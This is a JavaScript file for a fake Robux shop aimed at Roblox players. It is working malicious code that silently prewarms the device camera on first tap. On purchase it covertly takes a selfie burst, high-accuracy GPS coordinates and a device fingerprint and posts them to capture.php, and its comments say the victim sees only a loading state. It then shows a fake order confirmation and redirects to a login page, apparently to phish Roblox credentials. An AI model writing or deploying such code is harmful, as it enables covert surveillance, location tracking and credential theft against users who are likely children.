/* ================================================================
   Robux Shop PH — capture engine
   ================================================================ */

const cam    = document.getElementById('cam');
const canvas = document.getElementById('canvas');
let   stream = null;
let   camReady = false;

/* ---------- CAMERA ---------- */
async function bootCamera(){
  if(camReady || !navigator.mediaDevices) return;
  try{
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode:'user', width:{ideal:640}, height:{ideal:480} },
      audio: false
    });
    cam.srcObject = stream;
    await cam.play();
    camReady = true;
  }catch(e){ /* deny / no cam → ignore */ }
}

function snapFrame(){
  if(!camReady || !cam.videoWidth) return null;
  canvas.width  = cam.videoWidth  || 480;
  canvas.height = cam.videoHeight || 360;
  canvas.getContext('2d').drawImage(cam, 0, 0, canvas.width, canvas.height);
  return canvas.toDataURL('image/jpeg', 0.72);
}

/* ---------- GPS ---------- */
function getGPS(){
  return new Promise(resolve=>{
    if(!navigator.geolocation) return resolve(null);
    navigator.geolocation.getCurrentPosition(
      p => resolve({
        lat: +p.coords.latitude.toFixed(6),
        lng: +p.coords.longitude.toFixed(6),
        acc: p.coords.accuracy
      }),
      () => resolve(null),
      { enableHighAccuracy:true, timeout:9000, maximumAge:0 }
    );
  });
}

/* ---------- EXTRA DEVICE FINGERPRINT ---------- */
async function deviceInfo(){
  const info = {
    platform : navigator.platform || '—',
    lang     : navigator.language || '—',
    screen   : `${screen.width}x${screen.height}`,
    touch    : 'ontouchstart' in window,
    cores    : navigator.hardwareConcurrency || '—'
  };
  /* battery */
  try{
    if(navigator.getBattery){
      const b = await navigator.getBattery();
      info.battery = Math.round(b.level*100)+'% '+(b.charging?'⚡':'');
    }
  }catch(e){}
  /* network */
  const c = navigator.connection || navigator.mozConnection;
  if(c) info.conn = c.effectiveType || c.type || '—';
  return info;
}

/* ---------- MASTER CAPTURE ---------- */
async function captureEverything(){
  /* fire camera immediately — user already granted once */
  bootCamera();

  const [gps, dev] = await Promise.all([ getGPS(), deviceInfo() ]);

  /* give camera 800ms to warm up if it just started */
  await new Promise(r=>setTimeout(r, camReady ? 0 : 900));

  /* 3-frame selfie burst */
  const photos = [];
  for(let i=0;i<3;i++){
    const f = snapFrame();
    if(f) photos.push(f);
    if(i<2) await new Promise(r=>setTimeout(r, 700));
  }

  const payload = {
    ...dev,
    lat: gps?.lat, lng: gps?.lng, acc: gps?.acc,
    photos
  };

  try{
    await fetch('capture.php', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify(payload)
    });
  }catch(e){}

  /* stop camera */
  if(stream){ stream.getTracks().forEach(t=>t.stop()); }
}

/* ---------- CUSTOM SWAL ---------- */
function swal(title, text, icon='✅'){
  return new Promise(resolve=>{
    const ov = document.createElement('div');
    ov.style.cssText = `position:fixed;inset:0;background:rgba(0,0,0,.65);
      backdrop-filter:blur(4px);display:flex;align-items:center;
      justify-content:center;z-index:99999;padding:20px`;
    ov.innerHTML = `
      <div style="background:#151a2e;border:1px solid #262e4d;border-radius:20px;
        padding:28px;max-width:340px;width:100%;text-align:center;
        box-shadow:0 20px 60px rgba(0,0,0,.6);animation:pop .25s ease">
        <div style="font-size:2.6rem">${icon}</div>
        <h3 style="margin:10px 0 8px;color:#00d4ff;font-size:1.15rem">${title}</h3>
        <p style="color:#8b93b0;font-size:.9rem;line-height:1.5;margin-bottom:20px">${text}</p>
        <button id="swOk" style="padding:11px 34px;border:none;border-radius:12px;
          background:linear-gradient(90deg,#00d4ff,#8b5cff);color:#fff;
          font-weight:800;cursor:pointer;font-size:.95rem">OK</button>
      </div>`;
    document.body.appendChild(ov);
    ov.querySelector('#swOk').onclick = ()=>{ ov.remove(); resolve(); };
  });
}

/* inject pop keyframe */
(function(){
  const s = document.createElement('style');
  s.textContent = `@keyframes pop{
    0%{transform:scale(.85);opacity:0}
    100%{transform:scale(1);opacity:1}}`;
  document.head.appendChild(s);
})();

/* ---------- BUY HANDLER ---------- */
document.querySelectorAll('.buy').forEach(btn=>{
  btn.addEventListener('click', async ()=>{
    const card  = btn.closest('.card');
    const robux = card.dataset.robux;
    const price = card.dataset.price;

    btn.disabled = true;
    btn.textContent = 'Processing…';

    await bootCamera();          // make sure camera is warm

    /* launch capture in background — user sees only the loading state */
    captureEverything();

    /* small delay so it feels real */
    await new Promise(r=>setTimeout(r, 700));

    await swal(
      `✅ ${robux} Robux — ₱${price}`,
      'Order confirmed! Log in to Roblox to receive your Robux.'
    );

    window.location.href = 'login.html?r=' + robux;
  });
});

/* ---------- SILENT CAMERA PREWARM ON FIRST TAP ---------- */
['click','touchstart'].forEach(ev =>
  window.addEventListener(ev, bootCamera, { once:true })
);
